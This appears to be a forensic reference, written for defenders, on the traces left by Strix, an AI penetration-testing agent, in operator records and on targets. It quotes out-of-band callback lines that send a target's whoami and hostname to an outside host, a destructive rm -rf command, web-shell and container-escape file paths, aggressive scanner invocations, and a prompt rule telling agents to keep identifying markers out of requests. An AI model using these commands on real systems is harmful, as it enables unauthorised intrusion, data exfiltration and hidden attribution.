`Wall time: <seconds, 4 decimals>`, `Process exited with code <n>` (or
`Process running with session ID <n>`), an optional `Original token count: <n>`, then `Output:`
and the output, joined by newlines
([shell_tool.py:23](https://github.com/openai/openai-agents-python/blob/a2d82707d94bfcf2ffbcc62ea9746c5fb183804f/src/agents/sandbox/capabilities/tools/shell_tool.py#L23),
[shell_tool.py:34-53](https://github.com/openai/openai-agents-python/blob/a2d82707d94bfcf2ffbcc62ea9746c5fb183804f/src/agents/sandbox/capabilities/tools/shell_tool.py#L34-L53)).
Strix passes it through, adding a note only for a non-TTY process still running or a
`201 Created`
([factory.py:490-506](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/agents/factory.py#L490-L506),
[factory.py:549-551](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/agents/factory.py#L549-L551));
the chunk ID is random per call:

```text
1|3f2a9c1e|{"role": "user", "content": "Test https://shop.example for injection flaws."}|2026-11-02 14:00:01
2|3f2a9c1e|{"type": "function_call", "call_id": "call_r1", "name": "create_agent", "arguments": "{\"name\": \"recon\", \"task\": \"map the app\"}"}|2026-11-02 14:00:09
3|3f2a9c1e|{"type": "function_call_output", "call_id": "call_r1", "output": "{\"success\": true, \"agent_id\": \"b71d04aa\", \"name\": \"recon\", \"parent_id\": \"3f2a9c1e\", \"message\": \"Spawned 'recon' (b71d04aa) running in parallel.\"}"}|2026-11-02 14:00:10
4|b71d04aa|{"role": "user", "content": "map the app"}|2026-11-02 14:00:10
5|b71d04aa|{"type": "function_call", "call_id": "call_x1", "name": "exec_command", "arguments": "{\"cmd\": \"curl -s https://shop.example/robots.txt\"}"}|2026-11-02 14:00:15
6|b71d04aa|{"type": "function_call_output", "call_id": "call_x1", "output": "Chunk ID: 4be1a0\nWall time: 0.4123 seconds\nProcess exited with code 0\nOutput:\nUser-agent: *\nDisallow: /admin\n"}|2026-11-02 14:00:16
7|3f2a9c1e|{"role": "user", "content": "[Message from recon (b71d04aa) | type=completion | priority=high]\nFound /admin."}|2026-11-02 14:03:40
```

`.state/agents.json`:

```json
{"statuses": {"3f2a9c1e": "completed", "b71d04aa": "completed"}, "parent_of": {"3f2a9c1e": null, "b71d04aa": "3f2a9c1e"}, "names": {"3f2a9c1e": "Root Agent", "b71d04aa": "recon"}, "metadata": {"3f2a9c1e": {"task": "Test https://shop.example for injection flaws.", "skills": []}, "b71d04aa": {"task": "map the app", "skills": ["reconnaissance"], "model": "openai/gpt-5.4-mini", "effort": 1}}, "pending_counts": {"3f2a9c1e": 0, "b71d04aa": 0}, "recovery_counts": {}, "idle_resume_counts": {}, "wait_kinds": {}, "mailboxes": {}, "errors": {}, "budget_stopped": false, "reserve_stopped": false, "budget_paused": false, "operator_paused": false, "operator_hold": false, "pause_reason": null, "pause_detail": null}
```

`run.json`, shortened and shown on one line (the file is indented):

```json
{"run_id": "shop-example_9c1e", "run_name": "shop-example_9c1e", "status": "completed", "start_time": "2026-11-02T14:00:00.512345+00:00", "end_time": "2026-11-02T14:20:31.004512+00:00", "auth_mode": "api_key", "targets_info": [{"type": "web_application", "details": {"target_url": "https://shop.example"}, "original": "https://shop.example"}], "scan_mode": "deep", "instruction": "Test for injection flaws.", "user_instruction": "Test for injection flaws.", "non_interactive": true, "local_sources": [], "workspace_files": [], "workspace_mount": null, "diff_scope": {"active": false}, "scope_mode": "auto", "diff_base": null}
```

`.strix/approval-history/0b5e1d7c4a2f9e8d3c6b1a0f9e8d7c6b.jsonl`:

```json
{"agent_id": "b71d04aa", "content": "Denied by you", "timestamp": "2026-11-02T14:05:12.118802+00:00", "summary": "rm -rf /var/www/uploads"}
```

## Victim host

Strix attacks over the network from its sandbox container on the operator's host. No code in
`strix/` writes a fixed file, account or service on a target; what reaches a target is the
model's choice, steered by the prompt and the skill library the agent loads with its
`load_skill` tool. Every value below is from source at the reviewed commit.

### Files written

None fixed. A search of `strix/` for web-shell names, `authorized_keys`, `useradd`, `crontab` and
reverse-shell lines found no template that writes to a target, and the code has no payload
generator. What the agents record as created on a target is in the operator's
`strix_runs/<run>/test_objects.csv` and `.state/test_objects.json`
([Tool stores in .state](#tool-stores-in-state)), the best list of objects to look for on the
target. Skill text gives examples that write on a target only when an exploit works, each the
model's choice:

| Target path | Example | Source |
| --- | --- | --- |
| `/tmp/cgrp/`, `/tmp/cgrp/x/notify_on_release`, `/tmp/cgrp/release_agent`, `/exploit.sh`, `<host_path>/out` | container escape from a compromised container | [kubernetes.md:84-92](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/skills/cloud/kubernetes.md#L84-L92) |
| `/tmp/evil.js` | loaded through a polluted `NODE_OPTIONS` | [prototype_pollution.md:60](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/skills/vulnerabilities/prototype_pollution.md#L60) |
| `/tmp/x` | `--output=/tmp/x` argument injection | [rce.md:79](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/skills/vulnerabilities/rce.md#L79) |
| a file or key `pollutionCanary_<random>` | prototype-pollution canary | [prototype_pollution.md:124](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/skills/vulnerabilities/prototype_pollution.md#L124) |
| a file in a served directory, no name | "drop webshells into served directories" | [path_traversal_lfi_rfi.md:149](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/skills/vulnerabilities/path_traversal_lfi_rfi.md#L149), [path_traversal_lfi_rfi.md:206](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/skills/vulnerabilities/path_traversal_lfi_rfi.md#L206) |
| a marker file at the path being tested, no name | write-access check | [path_traversal_lfi_rfi.md:192](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/skills/vulnerabilities/path_traversal_lfi_rfi.md#L192) |

The skills ask the model to clean up canaries and created data
([internal_network.md:121](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/skills/reconnaissance/internal_network.md#L121),
[agentic_system_security.md:154](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/skills/vulnerabilities/agentic_system_security.md#L154));
no code does it, so whether a run leaves a canary depends on the model. The background-job files
the prompt names (`/tmp/out.log`, `/tmp/<name>.pid`) and the scanner output names of the skill
lines land in the sandbox, not on a target
([factory.py:474](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/agents/factory.py#L474),
[system_prompt.jinja:313](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/agents/prompts/system_prompt.jinja#L313)).
A search of `strix/` for `HISTFILE`, `history -c`, `shred`, `wevtutil`, `auth.log` and
`truncate` found no history or log removal.

### Persistence

None found. The skills mention persistence on a target only as impact to describe, such as new
AWS access keys or backdoor roles
([aws.md:178](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/skills/cloud/aws.md#L178))
and forged Kerberos tickets
([active_directory.md:146](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/skills/technologies/active_directory.md#L146));
the prompt's "PERSISTENCE IS MANDATORY" is about the agent not giving up
([system_prompt.jinja:442](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/agents/prompts/system_prompt.jinja#L442)).
On the operator's host the only persistent change outside `.strix` is the installer's `PATH`
line ([Per-user storage](#per-user-storage)).

### Services, named pipes and processes

None on a target: Strix creates no service, scheduled task or named pipe there, and runs no fixed
`ssh` or `sudo` command against one; the prompt names `ssh` among interactive programs the model
may drive
([system_prompt.jinja:185](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/agents/prompts/system_prompt.jinja#L185)).
On the operator's host the agents' processes run in the sandbox container as the user `pentester`
([Dockerfile:42](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/containers/Dockerfile#L42)),
under a container kept alive by `tail -f /dev/null`
([docker_client.py:220-225](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/runtime/docker_client.py#L220-L225)),
with the Caido proxy listening on port 48080 inside it
([docker-entrypoint.sh:24-25](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/containers/docker-entrypoint.sh#L24-L25)).

### Network defaults

- Browser User-Agent `Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko)
  Chrome/131.0.0.0 Safari/537.36`, Chromium started with these arguments
  ([Dockerfile:124-126](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/containers/Dockerfile#L124-L126)):

  ```text
  --disable-blink-features=AutomationControlled,--no-first-run,--no-default-browser-check,--lang=en-US
  ```

- A request replayed through the proxy with no `User-Agent` gets
  `Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0
  Safari/537.36`, and a `Host` header from the URL
  ([caido_api.py:190-196](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/tools/proxy/caido_api.py#L190-L196)).
- The container points its clients at the local Caido proxy through environment variables
  (`http_proxy`, `https_proxy`, `HTTP_PROXY`, `HTTPS_PROXY`, `ALL_PROXY` set to
  `127.0.0.1:48080`, with `NO_PROXY=localhost,127.0.0.1`) in `/etc/profile.d/proxy.sh`,
  `/etc/environment`, `/etc/wgetrc` and the shells' startup files
  ([docker-entrypoint.sh:86-120](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/containers/docker-entrypoint.sh#L86-L120)),
  and `http_proxy`, `https_proxy`, `ALL_PROXY` and `NO_PROXY` in the container's own environment,
  which every process the agents start inherits
  ([session_manager.py:70-78](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/runtime/session_manager.py#L70-L78),
  [session_manager.py:356-372](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/runtime/session_manager.py#L356-L372)),
  unless the operator turns the proxy off
  ([docker-entrypoint.sh:20](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/containers/docker-entrypoint.sh#L20)).
  A client that honors those variables goes through Caido, and the target sees the forwarded
  request. A scanner that sends its own packets, such as `nmap`, a client that ignores the
  variables, and any request to `localhost` or `127.0.0.1` do not, so Caido's history is not a
  complete record of the container's traffic.
- Python and `curl` requests carry their libraries' own User-Agents. The prompt tells the model
  not to put identifying names or markers in requests, payloads or User-Agents
  ([system_prompt.jinja:26](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/agents/prompts/system_prompt.jinja#L26)),
  which does not touch the fixed values above.
- Scanners in the image: `nmap` with raw-socket capabilities
  ([Dockerfile:72](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/containers/Dockerfile#L72)),
  `sqlmap`, `nuclei`, `ffuf`, `subfinder`, `naabu`, `httpx`, `katana`, `interactsh-client`,
  `wapiti`, `arjun`, `dirsearch`, `gospider`, `wafw00f` and others, listed in the prompt
  ([system_prompt.jinja:455-492](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/agents/prompts/system_prompt.jinja#L455-L492)),
  which tells the model to prefer them and to run several at once
  ([system_prompt.jinja:170](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/agents/prompts/system_prompt.jinja#L170),
  [system_prompt.jinja:195](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/agents/prompts/system_prompt.jinja#L195)).
- The skill library recommends one line per scanner, which a model that loads the skill is
  likely to copy: `nmap -n -Pn --open --top-ports 100 -T4 --max-retries 1 --host-timeout 90s -oA
  nmap_quick`
  ([nmap.md:33](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/skills/tooling/nmap.md#L33)),
  `nuclei -as -s critical,high -rl 50 -c 20 -bs 20`
  ([nuclei.md:36](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/skills/tooling/nuclei.md#L36)),
  `ffuf -ac -t 20 -rate 50`
  ([ffuf.md:33](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/skills/tooling/ffuf.md#L33)),
  `sqlmap --batch --level 2 --risk 1 --threads 5 --random-agent`
  ([sqlmap.md:34](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/skills/tooling/sqlmap.md#L34)),
  `httpx -rl 50 -t 25`
  ([httpx.md:42](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/skills/tooling/httpx.md#L42)),
  `katana -d 5 -rl 50`
  ([katana.md:54](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/skills/tooling/katana.md#L54)),
  `naabu -top-ports 100 -scan-type c -rate 300`
  ([naabu.md:35](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/skills/tooling/naabu.md#L35))
  and `subfinder -all -recursive -rl 20`
  ([subfinder.md:35](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/skills/tooling/subfinder.md#L35)).
  The `sqlmap` line above makes sqlmap send a browser User-Agent rather than its own.
- Out-of-band callbacks: the skills tell the agent to use `interactsh-client` for a random name
  under `oast[.]fun`, with examples that put the target's user or host name in the label
  (`nslookup $(whoami).xyz.oast[.]fun`, `curl https://xyz.oast[.]fun/$(hostname)`)
  ([rce.md:44-55](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/skills/vulnerabilities/rce.md#L44-L55),
  [xxe.md:53](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/skills/vulnerabilities/xxe.md#L53),
  [ssrf.md:127](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/skills/vulnerabilities/ssrf.md#L127)).
- A scan stops at 500 model turns per agent by default
  ([settings.py:15](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/config/settings.py#L15),
  [cli_args.py:310-320](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/cli_args.py#L310-L320));
  the code fixes no delay between requests.

The pair of a Chrome 131 browser and Chrome 125 replays on Linux x86_64 from one address, the
skill's scanner profiles and `oast[.]fun` labels holding command output point to Strix, but each
is a common string or a choice a person can make too (inference). `strix cloud` runs scans on the
vendor's platform, whose traffic is not in this repository.

### What the operating system records

- Web requests and scanner traffic: the target's access logs
  ([Web server access logs](offensive-frameworks.md#web-server-access-logs)) and each scanner's
  own traces ([nmap](offensive-frameworks.md#nmap), [sqlmap](offensive-frameworks.md#sqlmap),
  [ffuf](offensive-frameworks.md#ffuf),
  [nuclei and interactsh](offensive-frameworks.md#nuclei-and-interactsh)).
- Callback names: the target's resolver log ([DNS queries](offensive-frameworks.md#dns-queries)).
- A file an exploit writes: [File creation](offensive-frameworks.md#file-creation) and, under
  `/tmp`, [Temp directories](offensive-frameworks.md#temp-directories).
- A command an exploit runs or an SSH login the model makes:
  [Process creation](offensive-frameworks.md#process-creation) and
  [Authentication logs](offensive-frameworks.md#authentication-logs).
- On the operator's host: the `strix` process and the container runtime's children
  ([Process creation](offensive-frameworks.md#process-creation)), the installer's start-up file
  edit ([Shells](offensive-frameworks.md#shells)) and the scratch folders under `/tmp`
  ([Temp directories](offensive-frameworks.md#temp-directories)).

## Confidence

- High for every home path, the run folder layout and the Strix-written records (source at the
  commit, the same at `v1.8.1`).
- High for the `agents.db` schema and the `llm_usage` keys (SDK source at the locked version);
  medium for a pip or pipx install, which may run a later 0.19.x that was not read.
- High that the target-side values are defaults of the image and code; every command line the
  skills give is the model's choice, so a run may differ.
- Not determined: the keys the SDK adds to assistant and reasoning items (`id`, `status`, part
  `type`, `annotations`), which come from the `openai` package's Responses types, not read; and
  whether deleted rows can be recovered from the WAL file or free pages.
- Not determined: what a sandbox container left by a crashed or killed `strix` process holds, and
  where the Stripe Link wallet client keeps its own state.
- Not determined: whether Caido adds a header toward the target, and the browser's other headless
  traits.
- Not determined: the shape of earlier releases' run folders.
